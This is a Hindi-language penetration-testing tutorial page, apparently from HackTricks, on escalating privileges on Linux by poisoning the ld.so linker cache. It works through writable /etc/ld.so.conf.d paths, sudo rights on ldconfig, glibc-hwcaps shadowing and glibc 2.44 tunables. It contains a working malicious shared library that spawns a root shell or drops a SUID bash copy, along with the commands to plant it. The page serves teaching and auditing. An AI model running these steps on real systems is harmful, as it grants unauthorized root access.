# <span class="translation-source-anchor" id="ldso-privesc-exploit-example"></span>ld.so प्रिविलेज एस्केलेशन एक्सप्लॉइट का उदाहरण

{{#include ../../banners/hacktricks-training.md}}

यह पेज **सिस्टम लिंकर कैश को `/etc/ld.so.conf` या `ldconfig` के ज़रिए दूषित करने** के लिए एक केंद्रित लैब है। मिसिंग-लाइब्रेरी इंजेक्शन, लिखने योग्य `RPATH`/`RUNPATH`, `LD_PRELOAD` और अन्य सामान्य SUID लिंकर दुरुपयोग के लिए, [SUID साझा लाइब्रेरी और लिंकर का दुरुपयोग](suid-shared-library-and-linker-abuse.md) देखें।

## <span class="translation-source-anchor" id="prepare-the-environment"></span>वातावरण तैयार करें

अगले अनुभाग में आपको उन फ़ाइलों का कोड मिलेगा जिनका उपयोग हम परिवेश तैयार करने के लिए करेंगे

{{#tabs}}
{{#tab name="sharedvuln.c"}}

```c
#include <stdio.h>
#include "libcustom.h"

int main(){
    printf("Welcome to my amazing application!\n");
    vuln_func();
    return 0;
}
```

{{#endtab}}

{{#tab name="libcustom.h"}}

```c
#include <stdio.h>

void vuln_func();
```

{{#endtab}}

{{#tab name="libcustom.c"}}

```c
#include <stdio.h>

void vuln_func()
{
    puts("Hi");
}
```

{{#endtab}}
{{#endtabs}}

1. अपने मशीन पर उसी फ़ोल्डर में वे फ़ाइलें **बनाएँ**
2. **लाइब्रेरी** को **कंपाइल करें** : `gcc -shared -o libcustom.so -fPIC libcustom.c`
3. `libcustom.so` को `/usr/lib` में **कॉपी करें** और कैश रीफ़्रेश करें: `sudo cp libcustom.so /usr/lib && sudo ldconfig` (रूट विशेषाधिकार)
4. **कम्पाइल करें** **एक्ज़ीक्यूटेबल**: `gcc sharedvuln.c -o sharedvuln -lcustom`

### <span class="translation-source-anchor" id="check-the-environment"></span>परिवेश की जाँच करें

जाँचें कि _libcustom.so_ को _/usr/lib_ से **लोड** किया जा रहा है और आप बाइनरी को **एक्ज़ीक्यूट** कर सकते हैं।

```
$ ldd sharedvuln
	linux-vdso.so.1 =>  (0x00007ffc9a1f7000)
	libcustom.so => /usr/lib/libcustom.so (0x00007fb27ff4d000)
	libc.so.6 => /lib/x86_64-linux-gnu/libc.so.6 (0x00007fb27fb83000)
	/lib64/ld-linux-x86-64.so.2 (0x00007fb28014f000)

$ ./sharedvuln
Welcome to my amazing application!
Hi
```

### <span class="translation-source-anchor" id="useful-triage-commands"></span>उपयोगी ट्रायेज कमांड

किसी वास्तविक लक्ष्य पर हमला करते समय, **लाइब्रेरी का सटीक नाम** सत्यापित करें जिसकी बाइनरी को ज़रूरत है, लोडर अभी क्या **रिज़ॉल्व कर रहा है**, और लाइव कैश में बदलाव किए बिना किन कॉन्फ़िगर किए गए पाथ पर लिखा जा सकता है।<sup>[[1]](#references)[[2]](#references)[[5]](#references)</sup>

```bash
# Needed SONAME and program interpreter
readelf -d ./sharedvuln | grep NEEDED
interp=$(readelf -l ./sharedvuln | sed -n 's/.*interpreter: \(.*\)]/\1/p')

# Cached candidates and the path selected by the loader
ldconfig -p | grep -F libcustom
"$interp" --list ./sharedvuln 2>/dev/null
"$interp" --inhibit-cache --list ./sharedvuln 2>/dev/null
LD_DEBUG=libs ./sharedvuln 2>&1 | grep -E 'find library|trying file'

# Configuration, writable config objects, and every component of a configured path
grep -RnsEv '^[[:space:]]*(#|$)' /etc/ld.so.conf /etc/ld.so.conf.d 2>/dev/null
find /etc/ld.so.conf /etc/ld.so.conf.d -writable -ls 2>/dev/null
namei -l /home/ubuntu/lib

# Enumerate what ldconfig would scan without changing links (-X) or the cache (-N)
/sbin/ldconfig -N -X -v 2>/dev/null
```

`ldd` का उपयोग केवल किसी **विश्वसनीय** एक्ज़ीक्यूटेबल पर करें। कुछ इम्प्लीमेंटेशन या असामान्य ELF इंटरप्रेटर इसके कारण हमलावर-नियंत्रित कोड चला सकते हैं; `objdump -p ./file | grep NEEDED` सीधे डिपेंडेंसी को सुरक्षित रूप से सूचीबद्ध करता है। विश्वसनीय लक्ष्य के लिए, खोजे गए इंटरप्रेटर को `--list` के साथ चलाने पर वास्तविक रिज़ॉल्यूशन दिखता है। उस आउटपुट की तुलना `--inhibit-cache --list` से करें: अंतर साबित करता है कि सामान्य सर्च-पाथ नियम के बजाय `/etc/ld.so.cache` ने ऑब्जेक्ट चुना।<sup>[[1]](#references)[[4]](#references)</sup>

ध्यान रखने योग्य कुछ बातें:

- `sudo echo ... > /etc/ld.so.conf.d/x.conf` आम तौर पर **काम नहीं करता** , क्योंकि
  रीडायरेक्शन आपके मौजूदा शेल द्वारा किया जाता है। इसके बजाय
  `echo "/home/ubuntu/lib" | sudo tee /etc/ld.so.conf.d/privesc.conf`का उपयोग करें।
- **SUID/विशेषाधिकार-प्राप्त** बाइनरी **सुरक्षित-एक्ज़ीक्यूशन मोड** में चलती हैं: `LD_LIBRARY_PATH`
  को अनदेखा किया जाता है, जबकि `LD_PRELOAD` पर प्रतिबंध हैं (स्लैश वाले नाम
  अनदेखे किए जाते हैं, और केवल मानक डायरेक्टरी में setuid-चिह्नित लाइब्रेरी ही
  प्रीलोड की जा सकती हैं)। रूट द्वारा `ldconfig` चलाने के बाद, 
  `/etc/ld.so.conf` में सूचीबद्ध डायरेक्टरी `/etc/ld.so.cache` में शामिल हो सकती हैं, इसलिए यह गलत कॉन्फ़िगरेशन
  विशेषाधिकार-प्राप्त प्रोग्रामों को भी प्रभावित कर सकता है।<sup>[[1]](#references)[[2]](#references)</sup>
- सुरक्षित-एक्ज़ीक्यूशन मोड में `LD_DEBUG` को भी अनदेखा किया जाता है, जब तक कि `/etc/suid-debug` मौजूद न हो। इसलिए विशेषाधिकार-प्राप्त निष्पादन से आउटपुट की अपेक्षा करने के बजाय, समकक्ष गैर-SUID रन से उसका ट्रेस प्राप्त करें।<sup>[[1]](#references)</sup>
- glibc 2.33 और नए संस्करणों में, डायनेमिक लोडर 
  `--list-diagnostics` भी देता है, जो मशीन-पठनीय लोडर डायग्नोस्टिक्स और
  अंतर्निहित सर्च-पाथ जानकारी प्रिंट करता है, जब कोई हाइजैक अपेक्षा के अनुसार काम न करे।<sup>[[1]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="cache-and-soname-constraints"></span>कैश और SONAME की पाबंदियाँ

`ldconfig` कॉन्फ़िगर की गई डायरेक्टरी की हर मनमानी फ़ाइल को कैश नहीं करता: यह ELF हेडर जाँचता है, `lib*.so*` या `ld-*.so*` से मेल खाने वाले नाम पहचानता है, और पारंपरिक `libfoo.so -> libfoo.so.1 -> libfoo.so.1.12` चेन की अपेक्षा करता है। इसलिए इंजेक्ट किए गए ऑब्जेक्ट का लक्ष्य आर्किटेक्चर/क्लास, सटीक `DT_NEEDED` नाम (आमतौर पर उसका `DT_SONAME`) और वे सभी प्रतीक/संस्करण होने चाहिए जिन्हें विक्टिम resolve करता है।<sup>[[2]](#references)</sup>

```bash
readelf -h /home/ubuntu/lib/libcustom.so | grep -E 'Class:|Machine:'
readelf -d /home/ubuntu/lib/libcustom.so | grep SONAME
readelf -Ws /home/ubuntu/lib/libcustom.so | grep vuln_func
ldconfig -p | grep -F 'libcustom.so'
```

इस उदाहरण की तरह, लक्ष्य-विशिष्ट लाइब्रेरी को प्राथमिकता दें। किसी सामान्य SONAME को अधूरे ऑब्जेक्ट से छाया देने पर, इच्छित विशेषाधिकार-प्राप्त लक्ष्य के चलने से पहले उसे resolve करने वाली हर प्रक्रिया बाधित हो सकती है।<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="cached-path-persistence-and-atomic-swaps"></span>कैश किए गए पथ की स्थायित्व और परमाणु अदला-बदली

कैश में **लाइब्रेरी नाम से पाथनेम का** मैपिंग दर्ज होता है; इसमें शेयर्ड ऑब्जेक्ट एम्बेड नहीं होता। हमलावर के नियंत्रण वाले पाथनेम के कैश हो जाने के बाद, उस सटीक पथ पर ऑब्जेक्ट को बदलने से नई शुरू की गई प्रक्रियाएँ प्रभावित होती हैं—इसके लिए `ldconfig` फिर से चलाने की ज़रूरत नहीं होती। इससे जाँच-समय/उपयोग-समय का एक उपयोगी पैटर्न संभव होता है: प्रशासक द्वारा कैश दोबारा बनाने या निरीक्षण करने के दौरान एक वैध लाइब्रेरी उपलब्ध कराएँ, फिर पेलोड का नाम बदलकर उसे परमाणु रूप से उसकी जगह रख दें। मौजूदा प्रक्रियाएँ पहले से मैप किए गए अपने ऑब्जेक्ट का उपयोग करती रहती हैं।<sup>[[1]](#references)[[2]](#references)[[3]](#references)</sup>

```bash
cache_path=$("$interp" --list ./sharedvuln | awk '/libcustom\.so/{print $3; exit}')
cp ./payload.so "${cache_path}.new"
mv -f "${cache_path}.new" "$cache_path"
```

इसी तरह, `ld.so.conf` से दुर्भावनापूर्ण पंक्ति हटाने भर से पहले से लिखी गई प्रविष्टि अपने-आप हटती नहीं है: प्रशासक को अविश्वसनीय ऑब्जेक्ट हटाना, स्वामित्व/लेखन-अभिगम ठीक करना और कैश फिर से बनाना होगा। पुरानी कैश प्रविष्टि और अब भी सक्रिय कॉन्फ़िगरेशन पथ के बीच अंतर करने के लिए ऊपर दी गई `--inhibit-cache` तुलना का उपयोग करें।<sup>[[1]](#references)[[2]](#references)</sup>

## <span class="translation-source-anchor" id="exploit"></span>शोषण

इस परिदृश्य में मान लें कि व्यवस्थापक ने 
 `/etc/ld.so.conf.d/` के अंतर्गत एक फ़ाइल में एक असुरक्षित प्रविष्टि जोड़ी है, जिसे सिस्टम की 
`/etc/ld.so.conf` फ़ाइल शामिल करती है।<sup>[[1]](#references)[[2]](#references)</sup>

```bash
echo "/home/ubuntu/lib" | sudo tee /etc/ld.so.conf.d/privesc.conf
```

असुरक्षित फ़ोल्डर _/home/ubuntu/lib_ है (जहाँ हमें लिखने की अनुमति है)।\
**डाउनलोड करें और कंपाइल करें**—इस पथ के भीतर निम्नलिखित कोड:

```c
// gcc -shared -fPIC -Wl,-soname,libcustom.so -o libcustom.so libcustom.c

#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/types.h>

void vuln_func(void){
    setgid(0);
    setuid(0);
    puts("I'm the bad library");
    system("/bin/sh");
}
```

यदि आप अपेक्षा करते हैं कि **रूट** (या कोई अन्य विशेषाधिकार-प्राप्त खाता) बाद में असुरक्षित बाइनरी चलाएगा, तो आम तौर पर इंटरैक्टिव शेल शुरू करने के बजाय **रूट के स्वामित्व वाली आर्टिफ़ैक्ट** छोड़ना बेहतर होता है। उदाहरण के लिए:

```c
system("cp /bin/bash /tmp/rootbash && chmod 4755 /tmp/rootbash");
```

फिर, विशेषाधिकार-प्राप्त निष्पादन होने के बाद, आप `/tmp/rootbash -p` का उपयोग कर सकते हैं।

अब जबकि हमने गलत कॉन्फ़िगर किए गए पथ में **दुर्भावनापूर्ण libcustom लाइब्रेरी बनाई** है, तो डिफ़ॉल्ट कैश को सफल विशेषाधिकार-प्राप्त **`ldconfig`** चलाकर फिर से बनाना होगा। रीबूट से तभी मदद मिलेगी जब स्थानीय बूट प्रक्रिया वास्तव में इसे चलाती हो; अन्यथा, प्रशासक की कार्रवाई का इंतज़ार करें या उपलब्ध होने पर असुरक्षित sudo नियम का उपयोग करें।<sup>[[2]](#references)</sup>

ऐसा हो जाने पर **दोबारा जाँचें** कि `sharedvuln` एक्ज़ीक्यूटेबल `libcustom.so` लाइब्रेरी कहाँ से लोड कर रहा है:

```c
$ldd sharedvuln
	linux-vdso.so.1 =>  (0x00007ffeee766000)
	libcustom.so => /home/ubuntu/lib/libcustom.so (0x00007f3f27c1a000)
	libc.so.6 => /lib/x86_64-linux-gnu/libc.so.6 (0x00007f3f27850000)
	/lib64/ld-linux-x86-64.so.2 (0x00007f3f27e1c000)
```

जैसा कि आप देख सकते हैं, यह इसे **`/home/ubuntu/lib` से लोड कर रहा है** , और यदि कोई उपयोगकर्ता इसे चलाता है, तो एक शेल चलाया जाएगा:

```c
$ ./sharedvuln
Welcome to my amazing application!
I'm the bad library
$ whoami
ubuntu
```

> [!TIP]
> ध्यान दें कि इस उदाहरण में हमने विशेषाधिकार नहीं बढ़ाए हैं, लेकिन निष्पादित किए जाने वाले कमांड बदलकर और **रूट या किसी अन्य विशेषाधिकार-प्राप्त उपयोगकर्ता द्वारा असुरक्षित बाइनरी चलाए जाने का इंतज़ार करके** , हम विशेषाधिकार बढ़ा पाएँगे।

### <span class="translation-source-anchor" id="modern-glibc-hwcaps-shadowing"></span>आधुनिक `glibc-hwcaps` शैडोइंग

glibc 2.33 के बाद से, लोडर `glibc-hwcaps/<level>/` के नीचे मौजूद अनुकूलित लाइब्रेरी को **हर लाइब्रेरी खोज निर्देशिका** में प्राथमिकता दे सकता है। इसलिए, केवल `/home/ubuntu/lib` की जाँच करना पर्याप्त नहीं है: `ldconfig` द्वारा इंडेक्स किए जाने के बाद, `/home/ubuntu/lib/glibc-hwcaps/x86-64-v3/` जैसी लिखने योग्य संगत उपनिर्देशिका बेस लाइब्रेरी को छाया दे सकती है, जबकि अन्य CPU बेस ऑब्जेक्ट का उपयोग करते रहते हैं। इससे आर्किटेक्चर-चयनात्मक हाइजैक भी संभव होता है, जो किसी दूसरे CPU पर सत्यापन किए जाने पर नज़र से छूट सकता है।<sup>[[1]](#references)[[3]](#references)</sup>

```bash
# The loader prints the supported levels in priority order
"$interp" --help | sed -n '/Subdirectories of glibc-hwcaps/,$p'
find /home/ubuntu/lib/glibc-hwcaps -type d -writable -ls 2>/dev/null

# Example for a host that reports x86-64-v3 as supported
mkdir -p /home/ubuntu/lib/glibc-hwcaps/x86-64-v3
gcc -shared -fPIC -Wl,-soname,libcustom.so \
  -o /home/ubuntu/lib/glibc-hwcaps/x86-64-v3/libcustom.so libcustom.c
sudo ldconfig
ldconfig -p | grep -F libcustom.so
"$interp" --list ./sharedvuln | grep -F libcustom.so
```

glibc की मौजूदा हार्डनिंग मार्गदर्शिका डुप्लिकेट SONAME, गैर-डिफ़ॉल्ट खोज स्थानों और `glibc-hwcaps` उपनिर्देशिकाओं में मौजूद ऑब्जेक्ट से बचने की सलाह देती है। ऑडिट के दृष्टिकोण से, कॉन्फ़िगर की गई निर्देशिकाओं और उनके पैरेंट पथ के हिस्सों पर पुनरावर्ती रूप से स्वामित्व तथा लेखन-अभिगम की जाँच करें।<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="other-misconfigurations---same-vuln"></span>अन्य गलत कॉन्फ़िगरेशन - वही भेद्यता

पिछले उदाहरण में हमने एक ऐसी गलत कॉन्फ़िगरेशन बनाई थी जिसमें किसी प्रशासक ने **कॉन्फ़िगरेशन फ़ाइल के अंदर `/etc/ld.so.conf.d/` में एक गैर-विशेषाधिकार-प्राप्त फ़ोल्डर सेट किया था**।\
लेकिन अन्य गलत कॉन्फ़िगरेशन भी इसी भेद्यता का कारण बन सकती हैं: यदि आपके पास लोड की गई **कॉन्फ़िगरेशन फ़ाइल** में **लिखने की अनुमति** है, तो आप लिखने योग्य `/etc/ld.so.conf.d/` डायरेक्टरी में फ़ाइल बना सकते हैं, या `/etc/ld.so.conf` में लिख सकते हैं, तो आप इसी भेद्यता को कॉन्फ़िगर करके उसका फायदा उठा सकते हैं।<sup>[[1]](#references)[[2]](#references)</sup>

## <span class="translation-source-anchor" id="exploit-2"></span>एक्सप्लॉइट 2

**मान लें कि आपके पास `ldconfig` पर sudo विशेषाधिकार हैं**। `ldconfig` स्थितिगत आर्ग्युमेंट के रूप में स्कैन डायरेक्टरी स्वीकार करता है, इसलिए कैश-पॉइज़निंग का सबसे छोटा तरीका अक्सर बस यह होता है:<sup>[[2]](#references)</sup>

```bash
sudo ldconfig /tmp
```

वैकल्पिक रूप से, `-f` डिफ़ॉल्ट कैश आउटपुट को बनाए रखते हुए दूसरी कॉन्फ़िगरेशन फ़ाइल चुनता है। यह तब उपयोगी है जब कोई आर्ग्युमेंट फ़िल्टर स्थितिगत डायरेक्टरियों को रोकता हो, लेकिन `-f` की अनुमति देता हो, या जब कई पाथ इंजेक्ट करने हों:<sup>[[2]](#references)</sup>

```bash
cd /tmp
mkdir -p conf
echo "include /tmp/conf/*" > fake.ld.so.conf
echo "/tmp" > conf/evil.conf
```

अब, **पिछले एक्सप्लॉइट** में बताए अनुसार, **दुर्भावनापूर्ण लाइब्रेरी को `/tmp` के अंदर बनाएँ**।\
और अंत में, पाथ लोड करें और जाँचें कि बाइनरी लाइब्रेरी कहाँ से लोड कर रही है:

```bash
# -f changes the input configuration; the default output is still /etc/ld.so.cache
sudo ldconfig -f fake.ld.so.conf

ldd sharedvuln
	linux-vdso.so.1 =>  (0x00007fffa2dde000)
	libcustom.so => /tmp/libcustom.so (0x00007fcb07756000)
	libc.so.6 => /lib/x86_64-linux-gnu/libc.so.6 (0x00007fcb0738c000)
	/lib64/ld-linux-x86-64.so.2 (0x00007fcb07958000)
```

**जैसा कि आप देख सकते हैं, `ldconfig` पर sudo विशेषाधिकार होने पर आप इसी भेद्यता का फायदा उठा सकते हैं।** सीमित sudo नियम का आकलन करते समय विकल्पों का विवरण महत्वपूर्ण होता है: `-f` दूसरी कॉन्फ़िगरेशन चुनता है, लेकिन फिर भी `/etc/ld.so.cache` को दोबारा बनाता है; `-C` कैश को किसी दूसरी जगह भेजता है; `-N` कैश को दोबारा बनाने से रोकता है; और `-X` लिंक अपडेट होने से रोकता है, लेकिन **`-N` के साथ इस्तेमाल न किए जाने पर कैश फिर भी दोबारा बनाता है**। `-n` का अर्थ `-N` भी है, इसलिए यह दी गई डायरेक्टरियों में लिंक अपडेट कर सकता है, लेकिन कैश को पॉइज़न नहीं कर सकता; `-r` वैकल्पिक रूट के नीचे काम करता है और आम तौर पर होस्ट कैश को नहीं बदलता।<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="glibc-244-installing-a-prebuilt-cache"></span>glibc 2.44: पहले से बना कैश इंस्टॉल करना

glibc 2.44 में `ldconfig --install SOURCE` जोड़ा गया, जो पहले से बने कैश को चुने गए कैश गंतव्य पर एटॉमिक रूप से कॉपी करता है (जब तक `-C` या `-r` इसे न बदलें, होस्ट का `/etc/ld.so.cache` गंतव्य होता है)। इससे sudoers नियमों और विशेषाधिकार-प्राप्त रैपरों के लिए एक और ख़तरनाक आर्ग्युमेंट मिलता है: हमलावर **विशेषाधिकारों के बिना** एक वैध कैश बना सकता है, फिर अनुमत `--install` आह्वान का इस्तेमाल करके सिस्टम कैश बदल सकता है। इंस्टॉल पाथ कैश के मैजिक की जाँच करता है, लेकिन विश्वसनीय कॉन्फ़िगरेशन से उसकी प्रविष्टियाँ दोबारा नहीं बनाता।<sup>[[9]](#references)[[10]](#references)</sup>

```bash
# Build a valid cache as the unprivileged user. -X avoids changing symlinks.
/sbin/ldconfig -X -f /dev/null -t /dev/null \
  -C /tmp/evil.ld.so.cache /tmp
/sbin/ldconfig -p -C /tmp/evil.ld.so.cache | grep -F libcustom.so

# Dangerous when sudo permits ldconfig with attacker-selected arguments.
sudo /sbin/ldconfig --install /tmp/evil.ld.so.cache
"$interp" --list ./sharedvuln | grep -F libcustom.so
```

कैश में अभी भी लाइब्रेरी के बाइट्स नहीं, बल्कि **पाथनेम** होते हैं, इसलिए पीड़ित के शुरू होने पर `/tmp/libcustom.so` का मौजूद और संगत रहना ज़रूरी है। इसलिए glibc 2.44 पर केवल `-f`, स्थितिगत डायरेक्टरियों या `-t` को अस्वीकार करने वाले फ़िल्टर अधूरे हैं: `--install`/`-I` को भी अस्वीकार करें, या बेहतर होगा कि `ldconfig` का नियंत्रण किसी और को न दें।<sup>[[9]](#references)[[10]](#references)</sup>

## <span class="translation-source-anchor" id="glibc-244-cached-system-wide-tunables"></span>glibc 2.44: कैश में संग्रहीत सिस्टम-व्यापी ट्यूनेबल्स

glibc 2.44 से, `ldconfig` `/etc/tunables.conf` को भी पार्स करता है और उसकी सेटिंग्स को `/etc/ld.so.cache` में एक्सटेंशन के रूप में संग्रहीत करता है। यह फ़ाइल `include` निर्देशों और प्रति-प्रोसेस फ़िल्टरों को स्वीकार करती है। उपसर्ग दायरा नियंत्रित करते हैं: `@`/`onlysecure` केवल `AT_SECURE` प्रोसेस को लक्षित करता है, `$`/`nonsecure` उन्हें बाहर रखता है, और `*`/`anysecure` दोनों को शामिल करता है। **बिना उपसर्ग वाली प्रविष्टि डिफ़ॉल्ट रूप से गैर-सुरक्षित प्रोसेस पर लागू होती है**, इसलिए setuid, setgid या क्षमता-वृद्धि वाले प्रोग्रामों को प्रभावित करने के लिए हमलावर को स्पष्ट रूप से `@` या `*` का इस्तेमाल करना होगा। इससे ऑडिट का दायरा लाइब्रेरी डायरेक्टरियों से आगे बढ़ जाता है: लिखने योग्य ट्यूनेबल्स कॉन्फ़िगरेशन या शामिल की गई फ़ाइल, विशेषाधिकार-प्राप्त कैश के दोबारा बनाए जाने के बाद शुरू होने वाले प्रोग्रामों को प्रभावित कर सकती है।<sup>[[7]](#references)[[9]](#references)</sup>

इसी रिलीज़ में `ldconfig -t TUNCONF` भी जोड़ा गया है, जो किसी अन्य विकल्प से बदलाव न होने पर सामान्य कैश में लिखते हुए, एक वैकल्पिक ट्यूनेबल्स फ़ाइल चुनता है। इसलिए, केवल `-f` को रोकने की कोशिश करने वाले रैपर और sudo नियमों को `-t`, मनमानी स्थितीय डायरेक्टरियों, `--install` और कैश-आउटपुट में हेरफेर को भी अस्वीकार करना चाहिए।<sup>[[7]](#references)[[8]](#references)[[10]](#references)</sup>

```bash
# Detection / lab-only proof of cache influence
find /etc/tunables.conf -writable -ls 2>/dev/null
grep -nE '^[[:space:]]*include' /etc/tunables.conf 2>/dev/null
ldconfig --help | grep -E 'TUNCONF|tunables'
printf '*glibc.malloc.check=3\n' > /tmp/evil.tunconf
sudo ldconfig -t /tmp/evil.tunconf
"$interp" --list-tunables | grep -F glibc.malloc.check
sudo ldconfig                         # rebuild from the real configuration
```

### <span class="translation-source-anchor" id="target-selective-tunables"></span>लक्ष्य-विशिष्ट ट्यून करने योग्य पैरामीटर

`[proc:PATTERN]` फ़िल्टर नीचे दी गई प्रविष्टियाँ केवल तभी लागू करता है, जब निष्पादन योग्य फ़ाइल का पूरा `/proc/self/exe` पथ (यदि `PATTERN` की शुरुआत `/` से होती है) या उसका बेसनेम मेल खाता हो। फ़िल्टर अगले फ़िल्टर, `[]`, फ़ाइल के अंत या शामिल की गई फ़ाइल की सीमा पर समाप्त होता है। इससे दूषित कैश कम ध्यान खींचता है, क्योंकि बदले हुए व्यवहार को किसी एक विशेषाधिकार-प्राप्त पीड़ित तक सीमित रखा जा सकता है।<sup>[[7]](#references)</sup>

```ini
# Affect only this AT_SECURE executable; "-" also forbids env overrides.
[proc:/usr/bin/passwd]
-@glibc.malloc.check=3
[]
```

`-`/`nonoverridable` उपसर्ग `GLIBC_TUNABLES` को कैश किए गए मान को बदलने से रोकता है; `+`/`overridable` सामान्य ओवरराइड व्यवहार बहाल करता है। `AT_SECURE` प्रक्रियाओं के लिए, पर्यावरण चर को वैसे भी पूरी तरह अनदेखा किया जाता है। फ़ाइल फ़ॉर्मैट को संस्करण-विशिष्ट मानें—glibc परियोजना इसे स्थिर इंटरफ़ेस होने की गारंटी नहीं देती—और लक्षित प्रभाव आज़माने से पहले `"$interp" --list-tunables` से समर्थित नामों और मानों की सूची प्राप्त करें।<sup>[[7]](#references)[[9]](#references)</sup>

यह अपने-आप में मनमाने कोड का निष्पादन नहीं है। यह विशेषाधिकार-प्राप्त **लोडर के व्यवहार में हेरफेर** का एक साधन है: glibc स्पष्ट रूप से चेतावनी देता है कि सिस्टम-व्यापी मान, प्रति-ट्यून करने योग्य पैरामीटर सुरक्षा-जाँच के बिना, setuid/setgid प्रोग्रामों पर सुरक्षा-संवेदनशील ट्यून करने योग्य पैरामीटर लागू कर सकते हैं। सभी स्थितियों में काम करने वाले पेलोड की कल्पना करने के बजाय, लक्ष्य-विशिष्ट अलोकेटर बदलावों, CPU-सुरक्षा-मज़बूती में बदलावों या सेवा-अस्वीकृति की स्थितियों पर ध्यान दें।<sup>[[7]](#references)</sup>



## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [ld.so(8) - Linux मैनुअल पृष्ठ](https://man7.org/linux/man-pages/man8/ld.so.8.html)
- [2] [ldconfig(8) - Linux मैनुअल पृष्ठ](https://man7.org/linux/man-pages/man8/ldconfig.8.html)
- [3] [डायनेमिक लिंकर की सुरक्षा-मज़बूती - GNU C लाइब्रेरी](https://sourceware.org/glibc/manual/latest/html_node/Dynamic-Linker-Hardening.html)
- [4] [ldd(1) - Linux मैनुअल पृष्ठ](https://man7.org/linux/man-pages/man1/ldd.1.html)
- [5] [readelf (GNU बाइनरी यूटिलिटीज़)](https://www.sourceware.org/binutils/docs/binutils/readelf.html)
- [6] [डायनेमिक लिंकर डायग्नॉस्टिक्स (GNU C लाइब्रेरी)](https://sourceware.org/glibc/manual/latest/html_node/Dynamic-Linker-Diagnostics.html)
- [7] [सिस्टम-व्यापी ट्यून करने योग्य पैरामीटर (GNU C लाइब्रेरी 2.44)](https://sourceware.org/glibc/manual/2.44/html_node/System_002dwide-Tunables.html)
- [8] [सिस्टम-व्यापी ट्यून करने योग्य पैरामीटर जोड़ें: ldconfig भाग (पैच v6 1/4)](https://sourceware.org/pipermail/libc-alpha/2026-March/175984.html)
- [9] [GNU C लाइब्रेरी संस्करण 2.44 अब उपलब्ध है](https://sourceware.org/pipermail/libc-alpha/2026-July/179159.html)
- [10] [glibc 2.44 ldconfig स्रोत](https://sourceware.org/git/?p=glibc.git;a=blob;f=elf/ldconfig.c;hb=glibc-2.44)
{{#include ../../banners/hacktricks-training.md}}
